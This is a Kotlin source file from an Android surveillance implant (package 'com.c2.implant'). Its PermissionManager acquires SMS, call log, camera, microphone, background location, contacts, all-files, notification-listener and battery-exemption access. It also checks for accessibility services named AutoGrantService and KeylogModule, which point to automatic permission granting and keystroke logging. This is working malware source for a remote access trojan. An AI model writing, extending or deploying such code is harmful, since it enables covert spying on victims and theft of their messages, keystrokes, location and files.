package com.c2.implant.core.permissions

import android.Manifest
import android.app.Activity
import android.app.ActivityManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.content.SharedPreferences
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.os.PowerManager
import android.provider.Settings
import android.util.Log
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import com.c2.implant.receiver.WatchdogReceiver

object PermissionManager {
    private const val TAG = "PermMgr"
    private const val PREF_AUTOSTART_VISITED = "autostart_visited"

    fun getRequiredPerms(): Array<String> {
        val perms = mutableListOf<String>()
        perms += Manifest.permission.CAMERA
        perms += Manifest.permission.READ_SMS
        perms += Manifest.permission.SEND_SMS
        perms += Manifest.permission.RECEIVE_SMS
        perms += Manifest.permission.READ_PHONE_STATE
        perms += Manifest.permission.READ_CALL_LOG
        perms += Manifest.permission.WRITE_CALL_LOG
        perms += Manifest.permission.CALL_PHONE
        perms += Manifest.permission.RECORD_AUDIO
        perms += Manifest.permission.ACCESS_FINE_LOCATION
        perms += Manifest.permission.ACCESS_COARSE_LOCATION
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            perms += Manifest.permission.ACCESS_BACKGROUND_LOCATION
        }
        perms += Manifest.permission.READ_CONTACTS
        perms += Manifest.permission.WRITE_CONTACTS
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            perms += Manifest.permission.POST_NOTIFICATIONS
            perms += Manifest.permission.READ_MEDIA_IMAGES
            perms += Manifest.permission.READ_MEDIA_VIDEO
            perms += Manifest.permission.READ_MEDIA_AUDIO
        } else {
            perms += Manifest.permission.READ_EXTERNAL_STORAGE
            perms += Manifest.permission.WRITE_EXTERNAL_STORAGE
        }
        return perms.toTypedArray()
    }

    fun isGranted(ctx: Context, perm: String): Boolean = try {
        ContextCompat.checkSelfPermission(ctx, perm) == PackageManager.PERMISSION_GRANTED
    } catch (_: Throwable) { false }

    fun hasAllPerms(ctx: Context): Boolean {
        for (p in getRequiredPerms()) {
            if (!isGranted(ctx, p)) return false
        }
        return true
    }

    fun getDeniedPerms(ctx: Context): List<String> {
        val out = mutableListOf<String>()
        for (p in getRequiredPerms()) if (!isGranted(ctx, p)) out += p
        return out
    }

    fun getRationalePerms(act: Activity?): List<String> {
        if (act == null) return emptyList()
        val out = mutableListOf<String>()
        for (p in getRequiredPerms()) {
            if (!isGranted(act, p) &&
                ActivityCompat.shouldShowRequestPermissionRationale(act, p)) {
                out += p
            }
        }
        return out
    }

    fun requestPerms(act: Activity?, reqCode: Int) {
        if (act == null) return
        val needed = getDeniedPerms(act)
        if (needed.isEmpty()) return
        ActivityCompat.requestPermissions(act, needed.toTypedArray(), reqCode)
    }

    fun hasStorageManager(): Boolean {
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return true
        return Environment.isExternalStorageManager()
    }

    fun requestStorageManager(ctx: Context?): Boolean {
        if (ctx == null) return false
        if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) return false
        if (Environment.isExternalStorageManager()) return false
        val i = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
        i.data = Uri.parse("package:${ctx.packageName}")
        if (ctx !is Activity) i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        return try {
            ctx.startActivity(i); true
        } catch (_: Throwable) {
            try {
                val i2 = Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION)
                if (ctx !is Activity) i2.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                ctx.startActivity(i2); true
            } catch (_: Throwable) { false }
        }
    }

    fun hasBatteryExemption(ctx: Context?): Boolean {
        if (ctx == null) return false
        val pm = ctx.getSystemService(Context.POWER_SERVICE) as? PowerManager ?: return false
        return pm.isIgnoringBatteryOptimizations(ctx.packageName)
    }

    fun requestBatteryExemption(act: Activity?): Boolean {
        if (act == null || hasBatteryExemption(act)) return false
        return try {
            val i = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
            i.data = Uri.parse("package:${act.packageName}")
            act.startActivity(i); true
        } catch (e: Throwable) {
            Log.w(TAG, "battery settings failed", e); false
        }
    }

    fun hasNotifAccess(ctx: Context?): Boolean {
        if (ctx == null) return false
        val listeners = Settings.Secure.getString(
            ctx.contentResolver, "enabled_notification_listeners") ?: return false
        if (listeners.isEmpty()) return false
        val flat = ComponentName(
            ctx, com.c2.implant.modules.NotificationModule.Listener::class.java
        ).flattenToString()
        for (t in listeners.split(":")) if (t == flat) return true
        return false
    }

    fun requestNotifAccess(ctx: Context?): Boolean {
        if (ctx == null || hasNotifAccess(ctx)) return false
        return try {
            val i = Intent(Settings.ACTION_NOTIFICATION_LISTENER_SETTINGS)
            if (ctx !is Activity) i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i); true
        } catch (e: Throwable) {
            Log.w(TAG, "notif settings failed", e); false
        }
    }

    fun hasAccessibilityAccess(ctx: Context?): Boolean {
        if (ctx == null) return false
        return try {
            val enabled = Settings.Secure.getString(
                ctx.contentResolver,
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            ) ?: return false
            if (enabled.isEmpty()) return false
            val cn = ComponentName(
                ctx, com.c2.implant.auto.AutoGrantService::class.java
            ).flattenToString()
            val cn2 = ComponentName(
                ctx, com.c2.implant.modules.KeylogModule.Accessibility::class.java
            ).flattenToString()
            for (t in enabled.split(":")) {
                if (t.equals(cn, true) || t.equals(cn2, true)) return true
            }
            false
        } catch (_: Throwable) { false }
    }

    fun requestAccessibilityAccess(ctx: Context?): Boolean {
        if (ctx == null || hasAccessibilityAccess(ctx)) return false
        return try {
            val i = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
            if (ctx !is Activity) i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i); true
        } catch (e: Throwable) {
            Log.w(TAG, "a11y settings failed", e); false
        }
    }

    fun needsAutoStart(ctx: Context?): Boolean =
        OemAutoStartHelper.isAutoStartNeeded(ctx)

    fun requestAutoStart(act: Activity?): OemAutoStartHelper.AutoStartResult =
        OemAutoStartHelper.requestAutoStart(act)

    fun hasAutoStartAccess(ctx: Context?): Boolean {
        if (ctx == null) return false
        if (!OemAutoStartHelper.isAutoStartNeeded(ctx)) return true
        
        // FIX: Removed isExplicitlyRestricted. ColorOS sets that flag to true 
        // even when autostart is allowed. We now rely entirely on the user
        // confirming they visited the settings page.
        return try {
            prefs(ctx).getBoolean(PREF_AUTOSTART_VISITED, false)
        } catch (_: Throwable) { false }
    }

    fun markAutoStartVisited(ctx: Context?) {
        if (ctx == null) return
        try {
            prefs(ctx).edit().putBoolean(PREF_AUTOSTART_VISITED, true).apply()
        } catch (_: Throwable) {}
    }

    fun openAppSettings(ctx: Context?) {
        if (ctx == null) return
        try {
            val i = Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS)
            i.data = Uri.parse("package:${ctx.packageName}")
            if (ctx !is Activity) i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(i)
        } catch (_: Throwable) {}
    }

    fun canIUse(ctx: Context?, perm: String): Boolean =
        ctx != null && isGranted(ctx, perm)

    private fun prefs(ctx: Context): SharedPreferences =
        ctx.applicationContext.getSharedPreferences(
            WatchdogReceiver.PREFS_NAME, Context.MODE_PRIVATE)
}